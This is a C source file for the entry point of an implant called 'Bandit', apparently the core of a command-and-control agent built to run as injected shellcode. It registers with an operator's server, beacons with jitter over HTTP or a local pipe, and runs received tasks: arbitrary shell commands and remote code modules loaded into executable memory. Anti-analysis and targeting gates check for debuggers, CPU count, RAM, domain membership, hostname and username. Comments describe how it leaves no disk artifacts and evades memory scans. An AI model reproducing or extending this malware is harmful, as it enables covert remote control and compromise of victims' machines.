/*
 * entry.c — bandit_entry(), the only entry point. MUST be the first byte of the
 * blob; pic.ld places it first and build.sh verifies the offset is 0.
 *
 * Shape of a beacon cycle:
 *   gates -> REG -> { sleep(jitter) -> POLL/RESULT -> maybe TASK -> run } ...
 *
 * All state is on this function's stack. Nothing is written to the blob's own
 * image, so the blob runs correctly when mapped read-execute (see bandit.h).
 */
#include "bandit.h"

/* The patched config. Placed last inside the single output section by pic.ld;
 * pkg/bandit reads its offset out of the build manifest and patches there, so
 * there is no magic marker in the artifact for a memory scan to anchor on.
 *
 * `volatile` keeps the compiler from folding the filler values into code, and
 * the non-zero filler keeps the symbol in a section WITH contents (a zero
 * initialiser would land it in .bss and it would not be in the blob at all). */
__attribute__((section(".bcfg"), used))
volatile bandit_cfg_t g_cfg = { .abi = 0xFF };

#define RES_CAP   (256u * 1024u)
#define MOD_CAP   (256u * 1024u)
#define WIRE_CAP  (64u * 1024u)
#define BODY_CAP  (16u * 1024u)
#define ARENA_CAP (RES_CAP + MOD_CAP + 2u * WIRE_CAP + BODY_CAP)
#define MAX_FWD   64            /* chain fast-forward bound, see below */

/* Every buffer over a few hundred bytes lives in the arena, not on the stack.
 * Injected shellcode runs on somebody else's thread stack and must not assume
 * it has room; on the Windows target a frame over one page would also pull in
 * ___chkstk_ms, which no CRT is present to provide. */
typedef struct {
    bandit_cfg_t cfg;        /* mutable stack copy — chain_head advances here */
    u64 ctr;
    u8 *res;  u64 res_len;
    u8 *up;   u8 *dn;  u8 *body;
    u8 *mod;  u64 mod_len; u16 mod_total; u16 mod_got; u8 mod_id[16];
    u32 blank;
} state_t;

/* ------------------------------------------------------------------ */
/* result sink                                                         */
/* ------------------------------------------------------------------ */

static void res_put(void *ctx, const u8 *p, u64 n) {
    state_t *st = (state_t *)ctx;
    u64 room;
    if (!st || !st->res) return;
    room = RES_CAP - st->res_len;
    if (n > room) n = room;
    b_memcpy(st->res + st->res_len, p, n);
    st->res_len += n;
}

/* ------------------------------------------------------------------ */
/* little-endian helpers                                               */
/* ------------------------------------------------------------------ */

static u32 rd32(const u8 *p) {
    return (u32)p[0] | ((u32)p[1] << 8) | ((u32)p[2] << 16) | ((u32)p[3] << 24);
}
static u16 rd16(const u8 *p) { return (u16)((u32)p[0] | ((u32)p[1] << 8)); }
static void wr32(u8 *p, u32 v) {
    p[0] = (u8)v; p[1] = (u8)(v >> 8); p[2] = (u8)(v >> 16); p[3] = (u8)(v >> 24);
}
static void wr64(u8 *p, u64 v) { wr32(p, (u32)v); wr32(p + 4, (u32)(v >> 32)); }

/* ------------------------------------------------------------------ */
/* frame build / parse                                                 */
/* ------------------------------------------------------------------ */

static void up_key(const u8 reg_key[32], u64 ctr, u8 out[32]) {
    u8 m[41];
    b_memcpy(m, reg_key, 32);
    wr64(m + 32, ctr);
    m[40] = BW_KD_UP;
    sha256(m, sizeof(m), out);
    b_memset(m, 0, sizeof(m));
}

static void down_key(const u8 token[32], u8 out[32]) {
    u8 m[33];
    b_memcpy(m, token, 32);
    m[32] = BW_KD_DOWN;
    sha256(m, sizeof(m), out);
    b_memset(m, 0, sizeof(m));
}

/* build_up seals `body` into st->up and returns the total frame length. */
static u64 build_up(state_t *st, u8 kind, const u8 *body, u64 body_len) {
    u8 key[32], nonce[12];
    u8 *f = st->up;
    f[0] = BW_VER;
    f[1] = kind;
    b_memcpy(f + 2, st->cfg.agent_id, 16);
    wr64(f + 18, st->ctr);
    up_key(st->cfg.reg_key, st->ctr, key);
    b_memset(nonce, 0, sizeof(nonce));
    aead_seal(key, nonce, f, BW_UP_HDR, body, body_len, f + BW_UP_HDR);
    b_memset(key, 0, sizeof(key));
    st->ctr++;
    return BW_UP_HDR + body_len + BW_TAG;
}

/*
 * chain_accept implements the C3 authority check.
 *
 * Normal case: SHA256(token) == head, i.e. the handler revealed the immediate
 * predecessor image. The fast-forward case (j > 1) exists because tasks get
 * lost — a dropped reply, a killed proxy — and without it one lost token would
 * desynchronise the agent permanently. It is bounded at MAX_FWD so the check
 * can never be turned into a hashing DoS.
 *
 * REST-GAP, stated here because it is the one real weakness of this scheme:
 * head lives only in RAM. A RESTARTED Bandit resets to the baked root, so a
 * previously captured TASK frame becomes acceptable again. Persisting the head
 * would fix it and would also put a file on disk, which P4 forbids; the
 * trade was made in favour of leaving no artifact. An operator who cares about
 * the replay window should prefer short-lived chains and the local plane.
 */
static int chain_accept(state_t *st, const u8 token[32]) {
    u8 h[32];
    int j;
    b_memcpy(h, token, 32);
    for (j = 0; j < MAX_FWD; j++) {
        u8 next[32];
        sha256(h, 32, next);
        b_memcpy(h, next, 32);
        if (b_memcmp(h, (const void *)st->cfg.chain_head, 32) == 0) {
            b_memcpy((void *)st->cfg.chain_head, token, 32);
            b_memset(h, 0, sizeof(h));
            return 0;
        }
    }
    b_memset(h, 0, sizeof(h));
    return -1;
}

/* parse_down verifies and opens a DOWN frame in place. Returns the plaintext
 * length (written to `body`), or <0 to drop the frame silently. */
static i64 parse_down(state_t *st, const u8 *f, u64 n, u8 *body, u64 cap) {
    u8 key[32], nonce[12];
    u64 ct_n;

    if (n < BW_DOWN_HDR + BW_TAG) return -1;
    if (f[0] != BW_VER) return -1;
    if (f[1] != BW_TASK) return -1;                    /* NOP and anything else: drop */
    if (b_memcmp(f + 2, (const void *)st->cfg.agent_id, 16) != 0) return -1;
    if (chain_accept(st, f + 18) != 0) return -1;      /* <- the authority gate */

    ct_n = n - BW_DOWN_HDR;
    if (ct_n - BW_TAG > cap) return -1;
    down_key(f + 18, key);
    b_memset(nonce, 0, sizeof(nonce));
    if (aead_open(key, nonce, f, BW_DOWN_HDR, f + BW_DOWN_HDR, ct_n, body) != 0) {
        b_memset(key, 0, sizeof(key));
        return -1;
    }
    b_memset(key, 0, sizeof(key));
    return (i64)(ct_n - BW_TAG);
}

/* ------------------------------------------------------------------ */
/* HTTP framing: the pkg/polling JSON+base64 shape                     */
/* ------------------------------------------------------------------ */

static u64 hexify(const u8 *in, u64 n, u8 *out) {
    u64 i;
    for (i = 0; i < n; i++) {
        u8 hi = (u8)(in[i] >> 4), lo = (u8)(in[i] & 15);
        out[2 * i]     = (u8)(hi < 10 ? '0' + hi : 'a' + hi - 10);
        out[2 * i + 1] = (u8)(lo < 10 ? '0' + lo : 'a' + lo - 10);
    }
    return 2 * n;
}

/* wrap_json builds {"id":"<hex agent>","data":"<b64 frame>"} into `out`. */
static u64 wrap_json(const bandit_cfg_t *c, const u8 *frame, u64 n, u8 *out) {
    static const char P1[] = "{\"id\":\"";
    static const char P2[] = "\",\"data\":\"";
    static const char P3[] = "\"}";
    u64 o = 0;
    b_memcpy(out + o, P1, sizeof(P1) - 1); o += sizeof(P1) - 1;
    o += hexify((const u8 *)c->agent_id, 16, out + o);
    b_memcpy(out + o, P2, sizeof(P2) - 1); o += sizeof(P2) - 1;
    o += b64_encode(frame, n, out + o);
    b_memcpy(out + o, P3, sizeof(P3) - 1); o += sizeof(P3) - 1;
    return o;
}

/* round_trip sends one UP frame and returns a DOWN frame length in st->dn. */
static i64 round_trip(state_t *st, u64 up_len) {
    u8 *json;
    i64 got;
    u8 t = st->cfg.transport;
    int tried_fallback = 0;

again:
    if (t == BANDIT_T_LOCAL) {
        got = tr_local(&st->cfg, st->up, up_len, st->dn, WIRE_CAP);
        if (got >= 0) return got;
    } else {
        /* reuse the tail of the module buffer as scratch for the JSON body —
         * no second allocation, and MODLOAD cannot be in flight here. */
        json = st->mod + MOD_CAP / 2;
        {
            u64 jn = wrap_json(&st->cfg, st->up, up_len, json);
            got = tr_http(&st->cfg, json, jn, st->dn, WIRE_CAP);
            b_memset(json, 0, jn);
        }
        if (got > 0) {
            u8 *b64 = st->mod + MOD_CAP / 2;
            i64 vn = json_str(st->dn, (u64)got, "data", b64, MOD_CAP / 4);
            if (vn <= 0) return 0;                 /* no task in the reply */
            got = b64_decode(b64, (u64)vn, st->dn);
            b_memset(b64, 0, (u64)vn);
            return got;
        }
        if (got == 0) return 0;
    }

    if (!tried_fallback && (st->cfg.flags & BANDIT_F_FALLBACK)) {
        tried_fallback = 1;
        t = (u8)((t == BANDIT_T_LOCAL) ? BANDIT_T_HTTP : BANDIT_T_LOCAL);
        goto again;
    }
    return -1;
}

/* ------------------------------------------------------------------ */
/* tasks                                                               */
/* ------------------------------------------------------------------ */

/* run_task consumes a task body and leaves the answer in st->res. */
static u8 run_task(state_t *st, const u8 *body, u64 n, u32 *task_id) {
    u8 op;
    u64 arg_len;
    const u8 *arg;

    st->res_len = 0;
    if (n < BW_TASK_HDR) return BST_ERR;
    *task_id = rd32(body);
    op = body[4];
    arg_len = rd16(body + 5);
    if (BW_TASK_HDR + arg_len > n) return BST_ERR;
    arg = body + BW_TASK_HDR;

    /* if/else ladder, not a switch: a dense switch is lowered to a jump table
     * of absolute addresses, which a flat PIC blob cannot carry (bandit.h R2) */
    if (op == BOP_EXEC) {
        return (os_exec(arg, arg_len, res_put, st) == 0) ? BST_OK : BST_ERR;
    }
    if (op == BOP_SLEEP) {
        if (arg_len < 8) return BST_ERR;
        st->cfg.sleep_ms = rd32(arg);
        st->cfg.jitter_pct = rd32(arg + 4);
        if (st->cfg.jitter_pct > 90) st->cfg.jitter_pct = 90;
        return BST_OK;
    }
    if (op == BOP_MODLOAD) {
        u16 idx, total;
        u64 chunk;
        if (arg_len < 20) return BST_ERR;
        idx = rd16(arg + 16);
        total = rd16(arg + 18);
        chunk = arg_len - 20;
        if (idx == 0) {
            b_memcpy(st->mod_id, arg, 16);
            st->mod_len = 0;
            st->mod_got = 0;
            st->mod_total = total;
        } else if (b_memcmp(st->mod_id, arg, 16) != 0 || total != st->mod_total) {
            return BST_ERR;                     /* a different module mid-stream */
        }
        if (st->mod_len + chunk > MOD_CAP / 4) return BST_ERR;
        b_memcpy(st->mod + st->mod_len, arg + 20, chunk);
        st->mod_len += chunk;
        st->mod_got++;
        return BST_OK;
    }
    if (op == BOP_MODRUN) {
        bandit_api_t api;
        bandit_mod_fn fn;
        if (st->mod_len == 0 || st->mod_got != st->mod_total) return BST_ERR;
        if (os_protect_rx(st->mod, MOD_CAP / 4) != 0) return BST_ERR;
        api.abi = BANDIT_ABI;
        api.ctx = st;
        api.resolve = os_resolve;
        api.out = res_put;
        api.alloc = os_alloc;
        api.release = os_release;
        api.protect_rx = os_protect_rx;
        api.arg = arg;
        api.arg_len = arg_len;
        fn = (bandit_mod_fn)(void *)st->mod;     /* entry is at offset 0 */
        return (fn(&api) == 0) ? BST_OK : BST_ERR;
    }
    if (op == BOP_EXIT) {
        return BST_OK;                            /* the caller unwinds and scrubs */
    }
    if (op == BOP_STAGEUP) {
        /* Honest refusal. Staging a 30-38 MB Rascal is a real capability with
         * real decisions in it (where the image comes from, how it is executed,
         * what it leaves behind) and it ships as a MODULE, not as a hidden
         * branch in the core. Until that module exists this answers NOIMPL
         * rather than pretending. */
        return BST_NOIMPL;
    }
    return BST_NOIMPL;
}

/* ------------------------------------------------------------------ */
/* entry                                                               */
/* ------------------------------------------------------------------ */

static int gates_pass(const bandit_cfg_t *c) {
    if (c->gate_flags & BANDIT_G_NODEBUG) {
        if (os_debugged()) return 0;
    }
    if (c->gate_min_cpus) {
        u32 n = os_cpus();
        if (n && n < c->gate_min_cpus) return 0;   /* 0 = unknown -> skipped */
    }
    if (c->gate_min_ram_mb) {
        u64 m = os_ram_mb();
        if (m && m < c->gate_min_ram_mb) return 0;
    }
    if (c->gate_flags & BANDIT_G_DOMAIN) {
        int d = os_domain_joined();
        if (d == 0) return 0;                      /* -1 = cannot tell -> skipped */
    }
    if ((c->gate_flags & BANDIT_G_HOSTNAME) && c->gate_host_len) {
        u8 hn[128];
        int n = os_hostname(hn, sizeof(hn));
        u64 i;
        if (n <= 0 || (u64)n != c->gate_host_len) return 0;
        for (i = 0; i < (u64)n; i++) {
            u8 a = hn[i], b = c->gate_host[i];
            if (a >= 'a' && a <= 'z') a = (u8)(a - 32);
            if (b >= 'a' && b <= 'z') b = (u8)(b - 32);
            if (a != b) return 0;
        }
    }
    if ((c->gate_flags & BANDIT_G_USERNAME) && c->gate_user_len) {
        u8 un[128];
        int n = os_username(un, sizeof(un));
        u64 i;
        if (n <= 0 || (u64)n != c->gate_user_len) return 0;
        for (i = 0; i < (u64)n; i++) {
            u8 a = un[i], b = c->gate_user[i];
            if (a >= 'a' && a <= 'z') a = (u8)(a - 32);
            if (b >= 'a' && b <= 'z') b = (u8)(b - 32);
            if (a != b) return 0;
        }
    }
    return 1;
}

static u32 next_delay(const bandit_cfg_t *c, u64 tick) {
    u32 base = c->sleep_ms ? c->sleep_ms : 30000;
    u32 span, off;
    if (!(c->flags & BANDIT_F_JITTER) || c->jitter_pct == 0) return base;
    span = (base / 100) * c->jitter_pct;
    if (span == 0) return base;
    /* The clock is the only varying input available. It is NOT a CSPRNG and is
     * not used as one: jitter only has to be unpredictable to a log, and no key
     * or nonce is derived from it anywhere. */
    off = (u32)((tick >> 7) % (2 * span));
    return base - span + off;
}

static u64 build_reg_body(u8 *b) {
    u8 hn[128], un[128];
    int hl, ul;
    u64 o = 0;
#if defined(BANDIT_WINDOWS)
    b[o++] = 1;
#else
    b[o++] = 2;
#endif
#if defined(__aarch64__)
    b[o++] = 2;                       /* arch: 2 = arm64 */
#else
    b[o++] = 1;                       /* arch: 1 = x86-64 */
#endif
    wr32(b + o, os_pid()); o += 4;
    hl = os_hostname(hn, sizeof(hn));
    if (hl < 0) hl = 0;
    if (hl > 64) hl = 64;
    b[o++] = (u8)hl;
    b_memcpy(b + o, hn, (u64)hl); o += (u64)hl;
    ul = os_username(un, sizeof(un));
    if (ul < 0) ul = 0;
    if (ul > 64) ul = 64;
    b[o++] = (u8)ul;
    b_memcpy(b + o, un, (u64)ul); o += (u64)ul;
    return o;
}

int bandit_entry(void) {
    state_t st;
    u8 *arena;
    u64 up_len;
    u32 task_id = 0;
    u8 status = BST_OK;
    int have_result = 0;

    /* A single read of the patched config, straight onto the stack. */
    b_memcpy(&st.cfg, (const void *)&g_cfg, sizeof(st.cfg));
    if (st.cfg.abi != BANDIT_ABI) return 1;            /* unpatched blob: leave */
    if (st.cfg.host_len > BANDIT_HOST_MAX) return 1;
    if (st.cfg.path_len > BANDIT_PATH_MAX) return 1;
    if (st.cfg.pipe_len > BANDIT_PIPE_MAX) return 1;
    if (!gates_pass(&st.cfg)) {
        b_memset(&st.cfg, 0, sizeof(st.cfg));
        return 0;                                      /* wrong host: no beacon */
    }

    arena = (u8 *)os_alloc(ARENA_CAP);
    if (!arena) return 1;
    st.res  = arena;
    st.mod  = arena + RES_CAP;
    st.up   = arena + RES_CAP + MOD_CAP;
    st.dn   = st.up + WIRE_CAP;
    st.body = st.dn + WIRE_CAP;
    st.res_len = 0;
    st.mod_len = 0;
    st.mod_total = 0;
    st.mod_got = 0;
    st.blank = 0;
    st.ctr = os_tick();

    /*
     * The first frame is REG, every later one is RESULT or POLL — and the loop
     * is shaped SEND-then-sleep rather than sleep-then-send for one reason: so
     * the REG's REPLY goes through the same task path as any other.
     *
     * The previous shape called round_trip() for the REG and DISCARDED its
     * return value, then entered a sleep-first loop. A handler that piggybacks
     * a task on the registration reply — which is the natural thing to do, and
     * what happens whenever a task is queued before the agent first calls home
     * — had that task silently dropped. The agent kept beaconing, so from the
     * console it looked like the implant had ignored the operator. Found on
     * Windows the first time a task was queued BEFORE startup rather than typed
     * afterwards; it was latent on every plane and every OS.
     */
    up_len = build_up(&st, BW_REG, st.res, build_reg_body(st.res));
    st.res_len = 0;

    for (;;) {
        i64 got = round_trip(&st, up_len);

        if (got > 0) {
            i64 bn;
            st.blank = 0;
            bn = parse_down(&st, st.dn, (u64)got, st.body, BODY_CAP);
            if (bn >= 0) {
                int leaving = (bn >= 5 && st.body[4] == BOP_EXIT);
                status = run_task(&st, st.body, (u64)bn, &task_id);
                have_result = 1;
                b_memset(st.body, 0, BODY_CAP);
                if (leaving) break;
            }
            /* bn < 0 is a forged, replayed or foreign frame: dropped in silence */
        } else {
            st.blank++;
            if (st.cfg.max_blank && st.blank >= st.cfg.max_blank) break;
        }

        os_sleep_ms(next_delay(&st.cfg, os_tick()));

        if (have_result) {
            u8 *b = st.dn;                  /* dn is free until round_trip */
            u64 n = st.res_len;
            if (n > WIRE_CAP - BW_UP_HDR - BW_TAG - BW_RES_HDR)
                n = WIRE_CAP - BW_UP_HDR - BW_TAG - BW_RES_HDR;
            wr32(b, task_id);
            b[4] = status;
            wr32(b + 5, (u32)n);
            b_memcpy(b + BW_RES_HDR, st.res, n);
            up_len = build_up(&st, BW_RESULT, b, BW_RES_HDR + n);
            have_result = 0;
            st.res_len = 0;
        } else {
            up_len = build_up(&st, BW_POLL, st.res, 0);
        }
    }

    /* P4: scrub before leaving. The arena holds command output, module bytes
     * and derived keys; the stack copy holds the chain head and reg_key. */
    b_memset(arena, 0, ARENA_CAP);
    os_release(arena, ARENA_CAP);
    b_memset(&st, 0, sizeof(st));
    return 0;
}
